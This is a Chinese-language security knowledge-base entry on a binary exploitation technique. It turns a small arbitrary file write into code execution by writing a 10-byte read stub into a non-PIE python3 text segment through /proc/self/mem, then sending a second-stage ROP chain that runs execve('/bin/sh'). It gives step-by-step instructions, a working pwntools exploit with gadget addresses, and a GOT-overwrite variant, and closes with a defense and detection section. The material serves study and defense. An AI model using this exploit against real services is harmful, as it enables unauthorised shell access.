---
id: binary-pwn-proc-self-mem-text-stub-injection-staged-rop
title: 10 字节任意文件写改写 /proc/self/mem：覆写非 PIE text 注入 syscall 读取 stub，二段 ROP 拿 shell
type: scenario
domain: binary
path: binary/pwn/stack
technique: proc-self-mem-file-write-text-stub-staged-rop
tags:
- pwn
- proc-self-mem
- arbitrary-file-write
- self-injection
- code-patch
- shellcode
- rop
- non-pie
- linux
- syscall
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-14'
updated: '2026-12-14'
verification:
  verified_by: V1217
  verified_at: '2026-12-14T05:18:58+08:00'
  notes: 已对照原文全文与2张GDB截图核对：10字节写/proc/self/mem至0x4b0f80、stub机器码、寄存器现场(r12=_start)与二段ROP链均与原文一致；近邻卡为同原语不同手法，非同一利用链
url: /docs/binary/pwn/stack/binary-pwn-proc-self-mem-text-stub-injection-staged-rop/
draft: false
kb_aliases:
- /proc/self/mem 自注入
- 任意文件写改代码段
- 进程内代码注入
- text 段 stub 注入
- 受限字节写 shellcode
- 二段 ROP 载入
---

## 一句话结论

服务只给用户一个字节数极少的任意文件写（示例为 10 字节、任意 offset），不写普通文件而是把 `/proc/self/mem` 当目标：按虚拟地址改写自身进程 text 段即将执行的指令，注入 `pop rdi; mov rsi,rsp; mov rdx,r12; syscall; ret` 读取 stub；程序走到该处时 `read(0, rsp, r12)` 把二段 ROP 链读到栈顶，`ret` 进入 ROP，再用 `read` 把 `/bin/sh` 读到 bss 并 `execve`，在不依赖栈溢出的前提下完成代码执行。

## 原理

- **`/proc/self/mem` 是自身地址空间的文件视图**：`lseek` 到某个虚拟地址后 `write`，内核把数据写入该地址对应的进程内存，访问检查按“进程访问自身内存”处理。因此即使目标页是 `r-x` 的只读 text 段，进程写自己也是允许的——这提供了绕过页写权限的“任意地址写”原语，效果等同无需 ptrace 的进程自注入。
- **写接口来自程序本身**：程序实现 `open(filename, "wb")` + `seek(offset)` + `write(data)`，`filename`、`offset`、`data` 全部可控且未过滤 `/proc` 路径。把 filename 换成 `/proc/self/mem` 后，offset 即虚拟地址、data 即机器码字节（示例一次 10 字节，20 个 hex 字符）。
- **非 PIE 提供固定注入点**：目标解释器（`python3`）编译为 No PIE，text 基址固定（0x400000），可以精确选定一个必然执行到的位置。原文选 `main` 收尾 `0x4B0F71` 附近：`add rsp, 0x18; mov eax, r14d; pop ...; retn`，把 stub 写在返回前会顺序执行到的 `0x4B0F80`。
- **10 字节刚好容纳读取 stub**：`pop rdi`(1) + `mov rsi, rsp`(3) + `mov rdx, r12`(3) + `syscall`(2) + `ret`(1) = 10 字节。gdb 断在注入点可见 `r12` 是一个足够大的整数、`rsp` 指向栈顶；stub 执行后变成 `read(0, rsp, r12)`，攻击者随后发送的数据直接覆盖栈顶，`ret` 弹出即进入二段 ROP。
- **为什么能延长执行流**：原程序写完文件即正常结束，没有溢出点；但把 stub 放在 main 返回路径上，等价于把“退出”改成“再读一次输入并跳转”，控制流被劫持到攻击者栈数据上。
- **二段 ROP 规避 NX**：链上先 `read(0, bss, 8)` 把 `/bin/sh\x00` 读到可写 bss 作为字符串缓冲，再 `execve(bss, 0, 0)`；栈与 bss 均不可执行，执行只发生在已有可执行映射内，NX 不构成阻碍。
- **变体思路**：同样的“任意文件写 → `/proc/self/mem`”原语也可改 GOT（如把 `fopen@got` 写成 `system`，之后 `open("命令")` 即以文件名执行命令），适用于语言沙箱场景；能读 `/proc/self/maps` 时可先泄露基址再定位写点。

## 触发条件

- 程序向用户暴露“打开任意路径 + 按偏移写字节”的能力，哪怕单次字节数很少，且未拒绝 `/proc/self/mem` 等特殊文件。
- 目标二进制非 PIE（或能通过 `/proc/self/maps` 等得到基址），可以确定 text 中一个必然执行到的注入点。
- 注入点现场的寄存器状态可支撑一次读取系统调用：`rdi` 可被 stub 置 0、`rsi` 指向可写栈、`rdx` 有足够大的长度（如本例的 `r12`），或 stub 能在字节预算内自行设置这些寄存器。
- 进程内有可写缓冲（bss/堆）用于放置 `/bin/sh` 等数据；x86-64 环境，stub 机器码与架构匹配。

## 利用步骤

1. 逆向服务逻辑，确认写入接口的路径、偏移与字节数上限；`checksec` 确认目标二进制 No PIE、NX enabled。
2. 用 gdb 在程序收尾路径上找必然执行的地址（原文 `0x4B0F80`，`main+288`），观察 `rsp` 与 `r12` 等寄存器，确认可拼出 `read(0, rsp, r12)`。
3. 汇编出 10 字节 stub：`pop rdi; mov rsi, rsp; mov rdx, r12; syscall; ret`，转 hex。
4. 与服务的写文件交互：`filename=/proc/self/mem`，`offset=0x4B0F80`，`data=<stub hex>`；程序关闭文件后正常走到 main 收尾，顺序执行注入的 stub。
5. stub 的 `read` 把二段 ROP 链读到栈顶，`ret` 进入链：`read(0, bss, 8)` 读入 `/bin/sh\x00` → `execve(bss, 0, 0)`。
6. 发送 `/bin/sh\x00` 后与 shell 交互。

## PoC

```python
#coding=utf-8
from pwn import *
context.update(arch='amd64', os='linux')
p = process("./target")
elf = ELF('./python3.6')          # 目标解释器（No PIE）

p_rdi   = 0x0000000000421872
p_rsi   = 0x000000000042159a
p_rdx   = 0x00000000004026c1
p_rax   = 0x0000000000421095
syscall = 0x4b0f87

# 第一段：10 字节 stub，写进 /proc/self/mem 的 text 地址 0x4b0f80
stub = asm('''
    pop rdi
    mov rsi, rsp
    mov rdx, r12
    syscall
    ret
''')
p.sendlineafter(" :", "/proc/self/mem")
p.sendlineafter(" :", str(0x4b0f80))
p.sendlineafter(":", stub.hex())

# 第二段：ROP 链，被 stub 的 read(0, rsp, r12) 读到栈上
bss = elf.bss()
chain = flat([
    p_rdi, 0,
    p_rsi, bss,
    p_rdx, 0x8,
    p_rax, 0,          # sys_read
    syscall,
    p_rdi, bss,
    p_rsi, 0,
    p_rdx, 0,
    p_rax, 59,         # sys_execve
    syscall,
])
p.send(chain)
p.send("/bin/sh\x00")
p.interactive()
```

要点：gadget 地址与注入点偏移取自特定 `python3.6` 构建（非 PIE 固定），换目标需重新确认；`data` 以 hex 发送、单次上限 10 字节（20 个 hex 字符）。

## 变体与关联

- 变体：同一原语改 GOT 而非 text——把 `fopen@got` 覆写为 `system`，随后 `open('命令')` 用文件名触发命令执行；在 PHP `disable_functions` 场景有完整落地（见 [[web-php-rce-got-hijack-proc-self-mem-shellcode-disable-functions-rasp-bypass]]）。
- 关联：[[binary-pwn-proc-self-mem-text-syscall-number-patch-rop]]（同原语，一字节改 text 中系统调用号把 exit 变 read）、[[ctf-pwn-proc-self-mem-rodata-string-patch]]（同原语改写 `.rodata` 黑名单字符串）、[[web-php-rce-proc-self-maps-mem-recover-variable]]（maps+mem 恢复进程内变量）。
- 边界：程序拒绝 `/proc` 路径、用 `openat2`/`RESOLVE_BENEATH` 限制目录、单次写预算小于 stub 且无法多轮写、二进制 PIE 且无法泄露基址、注入点没有必然执行路径时，本手法失效或需要换利用点。W^X 本身不阻止该手法，因为改的是已有可执行映射中的指令。

## 检测与防御

- 拒绝特殊文件：文件写入/编辑类接口应拒绝 `/proc`、`/sys`、`/dev` 等路径，使用 `openat2` + `RESOLVE_BENEATH`/`RESOLVE_NO_SYMLINKS` 限定在允许目录内。
- 限制写原语：对用户可控的写入长度、偏移做白名单校验（如只允许写指定数据文件），不把“按虚拟地址写字节”的能力暴露给用户。
- 完整性保护：对 text 段做运行期完整性校验（对比内存与磁盘哈希），开启 PIE/ASLR 降低固定注入点可用性；用 SELinux/AppArmor 限制对 `/proc/*/mem` 的访问。
- 检测：监控进程打开 `/proc/self/mem` 并按地址写入的行为；异常的系统调用序列（正常收尾路径出现 `read` 后接 `execve`）；text 段字节在运行期被修改。
